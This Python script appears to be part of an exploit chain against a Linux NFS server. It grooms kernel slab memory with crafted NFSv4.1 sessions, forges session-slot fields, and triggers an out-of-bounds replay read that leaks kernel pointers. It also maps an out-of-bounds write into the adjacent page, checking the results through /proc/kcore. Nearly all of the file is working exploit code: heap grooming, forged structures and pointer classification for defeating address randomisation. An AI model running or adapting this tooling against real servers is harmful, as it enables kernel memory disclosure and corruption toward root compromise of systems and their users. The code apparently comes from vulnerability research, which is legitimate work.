#!/usr/bin/env python3
"""np_probe.py -- what lives in the physical page after a blocked-target
kmalloc-96 slot page, what the 4007-byte OOB replay leaks, and what the
top-slot store spill writes there (kcore oracle).

Blocked target: mountd --manage-gids + idmapd.  Priming with AUTH_UNIX is
replaced by the server's auth.unix.gid cache object (measured: ngroups=0 ->
kmalloc-8, ref=2), so the 14-gid triplet recipe cannot be used.
The replay/arm primitive itself still works (slot gi forged to the fixed
cpu_entry_area GROUP_INFO: request ngroups=0, so groups_equal matches).

Modes
  census   create victim sessions, classify anchor-page+1, arm+replay leak
  spill    like census but arm with a custom-length tag; kcore-diff page+1
  vary     sweep tag lengths to find the maximum store/decode window

usage: sudo env PYTHONPATH=<exp>/legacy:<exp> python3 np_probe.py MODE ...
"""
import argparse
import json
import os
import struct
import sys
import time

HERE = os.path.dirname(os.path.abspath(__file__))
# repo layout (agents/nextpage) or guest layout (experiments/nextpage)
CANDS = [os.path.dirname(HERE), os.path.join(os.path.dirname(HERE), "legacy"),
         "/home/lab/nfs2root/experiments", "/home/lab/nfs2root/experiments/legacy"]
for c in CANDS:
    if os.path.isdir(c) and c not in sys.path:
        sys.path.insert(0, c)

VSLOTS = 42
REPLAY_CACHE_LE = 0xFA2A0000
HLO, HHI = 0xFFFF800000000000, 0xFFFFFFFFFFFFFFFF

p = argparse.ArgumentParser()
p.add_argument("mode", choices=["census", "spill", "vary"])
p.add_argument("--host", default="10.0.3.50")
p.add_argument("--port", type=int, default=2049)
p.add_argument("--rounds", type=int, default=10)
p.add_argument("--fill", type=int, default=0)
p.add_argument("--guard", type=int, default=0)
p.add_argument("--sac", type=int, default=0)
p.add_argument("--conns", type=int, default=0)
p.add_argument("--names", type=int, default=0)
p.add_argument("--shuttle", default="")
p.add_argument("--vmamap", type=int, default=0)
p.add_argument("--vmaunmap", type=int, default=0)
p.add_argument("--align96", action="store_true")
p.add_argument("--align64", action="store_true")
p.add_argument("--taglen", type=int, default=64)
p.add_argument("--taglens", default="36,48,56,60,64,66,68,70,72,76,80,88")
p.add_argument("--uid", type=int, default=5000)
p.add_argument("--gids", type=int, default=0)
p.add_argument("--json", default="")
p.add_argument("--tag", default="run")
a = p.parse_args()
sys.argv = [sys.argv[0]]                                  # probe imports
os.environ.setdefault("AIM_HOST", a.host)
os.environ.setdefault("AIM_PORT", str(a.port))

import nfs2root_final as F                                # noqa: E402
import perm_inst1 as P                                    # noqa: E402
import tail_emp as T                                      # noqa: E402
from kcore import KCore                                   # noqa: E402
from probe_carve import find_session, slabs               # noqa: E402


_VMAS = []


def log(m=""):
    print(m, flush=True)


def k64(b, o):
    return struct.unpack_from("<Q", b, o)[0]


def k32(b, o):
    return struct.unpack_from("<I", b, o)[0]


def canon(v):
    return HLO <= v < HHI


class Vm:
    def __init__(self, kc):
        self.kc = kc
        sym = {}
        for line in open("/proc/kallsyms"):
            f = line.split()
            if len(f) >= 3:
                sym[f[2]] = int(f[0], 16)
        self.vmemmap = k64(kc.read(sym["vmemmap_base"], 8), 0)
        self.pageoff = k64(kc.read(sym["page_offset_base"], 8), 0)
        self.slab = {}
        try:
            for line in open("/proc/slabinfo"):
                f = line.split()
                try:
                    if len(f) >= 6:
                        self.slab[(int(f[3]), int(f[4]))] = f[0]
                except ValueError:
                    pass
        except OSError:
            pass
        self.names = {}

    def page(self, va):
        pfn = (va - self.pageoff) >> 12
        h = self.kc.read(self.vmemmap + pfn * 64, 64)
        flags = k64(h, 0)
        u = k32(h, 0x28)
        d = dict(pfn=pfn, flags=flags, slab=bool(flags & (1 << 9)),
                 cache=k64(h, 0x18), freelist=k64(h, 0x20),
                 inuse=u & 0xFFFF, objects=(u >> 16) & 0x7FFF,
                 frozen=(u >> 31) & 1)
        if d["slab"]:
            d["csize"] = k32(self.kc.read(d["cache"] + 0x18, 4), 0)
            d["name"] = self.cname(d["cache"])
            if d["name"] == "?":
                d["name"] = self.slab.get((d["csize"], d["objects"]), "?")
        return d

    def cname(self, cache):
        if not cache or not canon(cache):
            return "?"
        if cache in self.names:
            return self.names[cache]
        name = "?"
        for off in (0x58, 0x60, 0x68, 0x50, 0x70, 0x78, 0x80):
            try:
                q = k64(self.kc.read(cache + off, 8), 0)
                if not canon(q):
                    continue
                s = self.kc.read(q, 32).split(b"\0")[0]
                if s and all(32 <= c < 127 for c in s):
                    name = s.decode()
                    break
            except (ValueError, OSError):
                continue
        self.names[cache] = name
        return name

    def kind(self, raw, d):
        if d["slab"]:
            return "%s(iu=%d/%d%s)" % (d["name"], d["inuse"], d["objects"],
                                       ",fz" if d["frozen"] else "")
        if not raw or raw.count(0) == len(raw):
            return "zero/free"
        return "non-slab"


def make(nf, clid, n, cred=None):
    if cred:
        F.CRED[0] = cred
    try:
        return T.create_sess(nf, clid, n)
    finally:
        F.CRED[0] = None


def destroy(nf, sid):
    st, r, _ = nf.call(F.compound(b"", [F.p32(F.OP_DESTROY) + sid]))
    _s, ops = F.walk(r)
    return st == 0 and bool(ops) and not ops[0][1]


def exchange_name(nf, name):
    r = nf.call(F.compound(b"", [F.p32(F.OP_EXCHANGE_ID)
                                 + F.p64(int.from_bytes(os.urandom(8), "big"))
                                 + F.opaque(name)
                                 + F.p32(0) + F.p32(0) + F.p32(0)]))[1]
    st, ops = F.walk(r)
    return st == 0 and bool(ops) and not ops[0][1]


def prime_same(nf, sid, n, uid, gids):
    """Same uid for every slot: one server cache object (ref grows), fast."""
    cred = (uid, list(gids), b"t")
    ok = 0
    for i in range(n):
        F.CRED[0] = cred
        try:
            st = T.seq(nf, sid, 1, 1, i, b"", F.AUTH_UNIX)[0]
        except OSError:
            st = -1
        finally:
            F.CRED[0] = None
        ok += st == 0
    return ok


def find_anchor(m):
    by = {s["addr"]: s for s in m}
    for s in m:
        if s["off"] != 0xF60:
            continue
        w = by.get(s["addr"] - 0x60)
        if w and w["off"] == 0xF00 and w["page"] == s["page"]:
            return s, w
    return None, None


def mk_tag(n, fill):
    """corrupt_tag-shaped fields for tag byte 0 at reply offset 32.
    Copy length (measured) = 32 + n + 4, so bytes >= 89 spill to page+1.
    Spill[0:7] = tag[57:64]; spill[7:11] = opcnt (00 00 00 01)."""
    t = bytearray(max(n, 64))
    t[0] = fill
    struct.pack_into("<I", t, 1, 0xFFFFFFFF)          # -> slot+8  uid
    struct.pack_into("<I", t, 5, 0xFFFFFFFF)          # -> slot+0xc gid
    struct.pack_into("<Q", t, 9, T.GROUP_INFO)        # -> slot+0x10 gi
    struct.pack_into("<I", t, 57, 4096)               # -> spill[0:4]
    struct.pack_into("<H", t, 61, 1)                  # -> spill[4:6]
    t[63] = 0x02 | 0x04 | 0x08                        # -> spill[6]
    return bytes(t[:n])


def spill_store(nf, kc, sid, t, taglen, fill):
    """Store ON the top slot itself: the 100-byte copy goes to t+0x47 and
    the last 11 bytes cross into page+1.  gi is the request cred (not the
    armed GROUP_INFO), so free_svc_cred is safe."""
    sq = P.read_slot(kc, t["addr"])["seqid"] + 1
    return T.seq(nf, sid, sq, 1, t["idx"], mk_tag(taglen, fill))[0]


def arm(nf, kc, sid, t, w, taglen, fill):
    sq = P.read_slot(kc, w["addr"])["seqid"] + 1
    st1 = T.seq(nf, sid, sq, 1, w["idx"], mk_tag(taglen, fill))[0]
    # second store not needed for the read: store1 already fills the slot
    # head via the in-page successor overflow; but status must be crafted
    # to replay_cache.  Use the standard 42-byte short_tag for that.
    sq = P.read_slot(kc, w["addr"])["seqid"] + 1
    st2 = T.seq(nf, sid, sq, 1, w["idx"], F.short_tag(T.GROUP_INFO))[0]
    ta = P.read_slot(kc, t["addr"])
    return st1, st2, ta


def replay(nf, kc, sid, t):
    b = P.read_slot(kc, t["addr"])
    st, body, full = T.seq(nf, sid, b["seqid"], 1, t["idx"])
    blob = full[-4096:] if len(full) >= 4096 else b""
    return st, blob, b


def diff(a, b, n):
    return [(i, a[i], b[i]) for i in range(min(n, len(a), len(b))) if a[i] != b[i]]


def stats(m):
    offs = sorted(s["off"] for s in m)
    pages = {}
    for s in m:
        pages.setdefault(s["page"], 0)
        pages[s["page"]] += 1
    return offs[0], offs[-1], pages


def main():
    log("[*] np_probe mode=%s N=%d fill=%d guard=%d sac=%d conns=%d names=%d "
        "shuttle=%r a96=%s a64=%s taglen=%d uid=%d gids=%d"
        % (a.mode, a.rounds, a.fill, a.guard, a.sac, a.conns, a.names,
           a.shuttle, a.align96, a.align64, a.taglen, a.uid, a.gids))
    kc = KCore()
    vm = Vm(kc)
    nf = T.RPC()
    clid = T.exchange_id(nf)
    carrier, _ = make(nf, clid, 4)
    log("[*] carrier=%s slab96=%d slab64=%d slab8=%d"
        % (carrier.hex(), slabs("kmalloc-96"), slabs("kmalloc-64"),
           slabs("kmalloc-8")))
    if a.fill:
        t0 = time.time()
        for _ in range(a.fill):
            make(nf, clid, VSLOTS)
        log("[*] fill %d x42 (%.1fs) slab96=%d"
            % (a.fill, time.time() - t0, slabs("kmalloc-96")))
    socks = []
    shuttle = None
    if a.shuttle:
        kk, rr = (int(x) for x in a.shuttle.split(","))
        shuttle = (kk, rr)
    near = None
    if a.align96:
        prev = slabs("kmalloc-96")
        n = 0
        while n < 8000:
            make(nf, clid, 1)
            n += 1
            if slabs("kmalloc-96") > prev:
                break
        for _ in range(VSLOTS - 1):
            make(nf, clid, 1)
        log("[*] align96 once: +%d + %d single-slot sessions (slab96=%d)"
            % (n, VSLOTS - 1, slabs("kmalloc-96")))
        a.align96 = False
    out = open(a.json, "a") if a.json else None
    rows = []
    for r in range(a.rounds):
        t0 = time.time()
        if a.sac:
            for _ in range(a.sac):
                s, _ = make(nf, clid, VSLOTS)
                destroy(nf, s)
        if a.guard:
            for _ in range(a.guard):
                make(nf, clid, VSLOTS)
        if shuttle:
            kk, rr = shuttle
            for _ in range(rr):
                ss = [make(nf, clid, min(160, kk * VSLOTS))[0]
                      for _ in range(kk)]
                for s in ss:
                    nf.call(F.compound(b"", [F.p32(F.OP_DESTROY) + s]))
        if a.align96:
            prev = slabs("kmalloc-96")
            n = 0
            while n < 8000:
                make(nf, clid, 1)
                n += 1
                if slabs("kmalloc-96") > prev:
                    break
            for _ in range(VSLOTS - 1):
                make(nf, clid, 1)
        if a.align64:
            for _ in range(63):
                try:
                    c = T.RPC()
                    st, _o = T.bind_conn(c, carrier)
                    if st == 0:
                        socks.append(c)
                    else:
                        c.close()
                except OSError:
                    pass
        if a.names:
            for _ in range(a.names):
                exchange_name(nf, b"N" * 64)
        if a.conns:
            for _ in range(a.conns):
                try:
                    c = T.RPC()
                    st, _o = T.bind_conn(c, carrier)
                    if st == 0:
                        socks.append(c)
                    else:
                        c.close()
                except OSError:
                    pass
        if a.vmamap:
            import mmap
            for _ in range(a.vmamap):
                try:
                    _VMAS.append(mmap.mmap(-1, 4096))
                except OSError:
                    break
        if a.vmaunmap and _VMAS:
            for mv in _VMAS[:a.vmaunmap]:
                try:
                    mv.close()
                except Exception:
                    pass
            del _VMAS[:a.vmaunmap]
        t = w = None
        m = []
        t_v = time.time()
        for attempt in range(8):
            sid, mx = make(nf, clid, VSLOTS)
            primed = prime_same(nf, sid, VSLOTS, a.uid + (r % 7),
                                range(a.gids))
            t_f = time.time()
            sess, _ = find_session(kc, sid, near)
            if attempt == 0:
                dtf = time.time() - t_f
            _ = t_f
            if not sess:
                destroy(nf, sid)
                continue
            near = sess
            m = T.map_slots(kc, sess, VSLOTS)
            for i, s in enumerate(m):
                s["idx"] = i
            t, w = find_anchor(m)
            if t:
                break
            destroy(nf, sid)
            t = w = None
        if not t:
            log("[%d] no single-page 0xF60/0xF00 pair" % r)
            continue
        tpage = t["page"]
        pnext = tpage + 0x1000
        dnext = vm.page(pnext)
        try:
            raw0 = kc.read(pnext, 0x1000)
        except (ValueError, OSError):
            raw0 = b""
        kind = vm.kind(raw0, dnext)
        pointers = []
        for o in range(0, min(len(raw0), 0x200) - 7, 8):
            v = k64(raw0, o)
            if canon(v):
                pointers.append((o, v))
        log("[%2d] %s off %#x..%#x nsp=%d t=%d/%#x w=%d/%#x | s96=%d s64=%d"
            " | p+1 %#x %s ptrs0=%d" %
            (r, sid.hex()[:12], stats(m)[0], stats(m)[1], len(stats(m)[2]),
             t["idx"], t["addr"], w["idx"], w["addr"], slabs("kmalloc-96"),
             slabs("kmalloc-64"), pnext, kind, len(pointers)))
        log("       phases: victim/prime+find %.2fs (find %.2fs)"
            % (time.time() - t_v, locals().get("dtf", -1)))
        if raw0 and raw0.count(0) != len(raw0):
            log("       p+1[0:0x30]=%s" % raw0[:0x30].hex())
        row = dict(r=r, sid=sid.hex(), t=("%#x" % t["addr"]),
                   w=("%#x" % w["addr"]), tpage=("%#x" % tpage),
                   pnext=("%#x" % pnext), nsp=len(stats(m)[2]),
                   kind=kind, cache=dnext.get("name"),
                   inuse=dnext.get("inuse"), objects=dnext.get("objects"),
                   frozen=dnext.get("frozen"), ptrs=[(o, "%#x" % v)
                                                    for o, v in pointers[:12]],
                   primed=primed, mx=mx)
        taglens = ([a.taglen] if a.mode in ("census", "spill")
                   else [int(x) for x in a.taglens.split(",")])
        row["spill"] = {}
        armed_any = False
        if a.mode in ("spill", "vary"):
            for tl in taglens:
                fill = 0x41 + (tl % 26)
                st_w = spill_store(nf, kc, sid, t, tl, fill)
                try:
                    raw1 = kc.read(pnext, 0x1000)
                except (ValueError, OSError):
                    raw1 = b""
                ch = diff(raw0, raw1, 0x40)
                skip = 0x1000 - ((t["addr"] + 0x47) & 0xFFF)
                log("       spill tag=%d st=%s skip=%#x kdiff=%s "
                    "p+1[0:16]=%s" % (tl, st_w, skip,
                                      [(o, "%02x->%02x" % (x, y))
                                       for o, x, y in ch[:16]],
                                      raw1[:16].hex()))
                row["spill"][tl] = dict(st=st_w, skip=skip,
                                        kdiff=[(o, x, y) for o, x, y in ch],
                                        p1=raw1[:16].hex())
                raw0 = raw1
        # arm through the 0x60 predecessor and read 4007 bytes of page+1
        fill = 0x41 + (taglens[-1] % 26)
        st1, st2, ta = arm(nf, kc, sid, t, w, 64, fill)
        try:
            raw2 = kc.read(pnext, 0x1000)
        except (ValueError, OSError):
            raw2 = raw0
        rep_ok = (ta["status"] == REPLAY_CACHE_LE
                  and ta["datalen"] == 4096 and ta["gi"] == T.GROUP_INFO
                  and ta["opcnt"] == 1)
        if rep_ok:
            st_r, blob, _ = replay(nf, kc, sid, t)
            skip = 0x1000 - ((t["addr"] + 0x47) & 0xFFF)
            if blob:
                armed_any = True
                p1 = blob[skip:skip + 0x40]
                eq = blob[skip:] == raw2[:len(blob) - skip]
                log("       arm st=%s/%s ok blob=%d skip=%#x p1==kcore=%s "
                    "blob[%#x:%#x]=%s" % (st1, st2, len(blob), skip, eq,
                                          skip, skip + 16, p1[:16].hex()))
                row["arm"] = dict(ok=True, blob=len(blob), skip=skip, eq=eq,
                                  p1=p1[:0x40].hex())
                pl = []
                full1 = blob[skip:skip + 0x200]
                for o in range(0, len(full1) - 7, 8):
                    q = k64(full1, o)
                    if not canon(q):
                        continue
                    cls = "text" if 0xffffffff80000000 <= q < 0xffffffffc0000000 else (
                        "module" if 0xffffffffc0000000 <= q < 0xffffffffe0000000 else
                        "heap")
                    tgt = "?"
                    if cls == "heap":
                        try:
                            pi = vm.page(q)
                            tgt = vm.kind(b"", pi)
                        except (ValueError, OSError):
                            tgt = "?"
                    pl.append((o, "%#x" % q, cls, tgt))
                row["ptrs_blob"] = pl
                row["p1raw"] = full1[:0x80].hex()
                if pl:
                    log("       leak ptrs: %s"
                        % " ".join("+%#x:%s(%s)" % (o, v, c)
                                   for o, v, c, _t in pl[:10]))
            else:
                row["arm"] = dict(ok=False, st_r=st_r)
        else:
            row["arm"] = dict(ok=False, status=ta["status"])
            log("       arm failed status=%#x" % ta["status"])
        rows.append(row)
        if out:
            out.write(json.dumps(row) + "\n")
            out.flush()
    if out:
        out.close()
    ok = [x for x in rows if any(v.get("armed") for v in x["spill"].values())]
    from collections import Counter
    cc = Counter(x["kind"] for x in rows)
    log("[=] rounds=%d armed=%d kinds=%s"
        % (len(rows), len(ok), dict(cc)))
    classes = {}
    for x in rows:
        for _o, _v, c, tgt in x.get("ptrs_blob", []):
            k = (c, tgt)
            classes[k] = classes.get(k, 0) + 1
    log("[=] leaked pointer classes: %s" % dict(classes))
    for x in rows:
        log("    r%d %s t=%s p+1=%s %s ptrs=%s"
            % (x["r"], x["sid"][:10], x["t"], x["pnext"], x["kind"],
               x["ptrs"][:5]))
    return 0


if __name__ == "__main__":
    sys.exit(main())
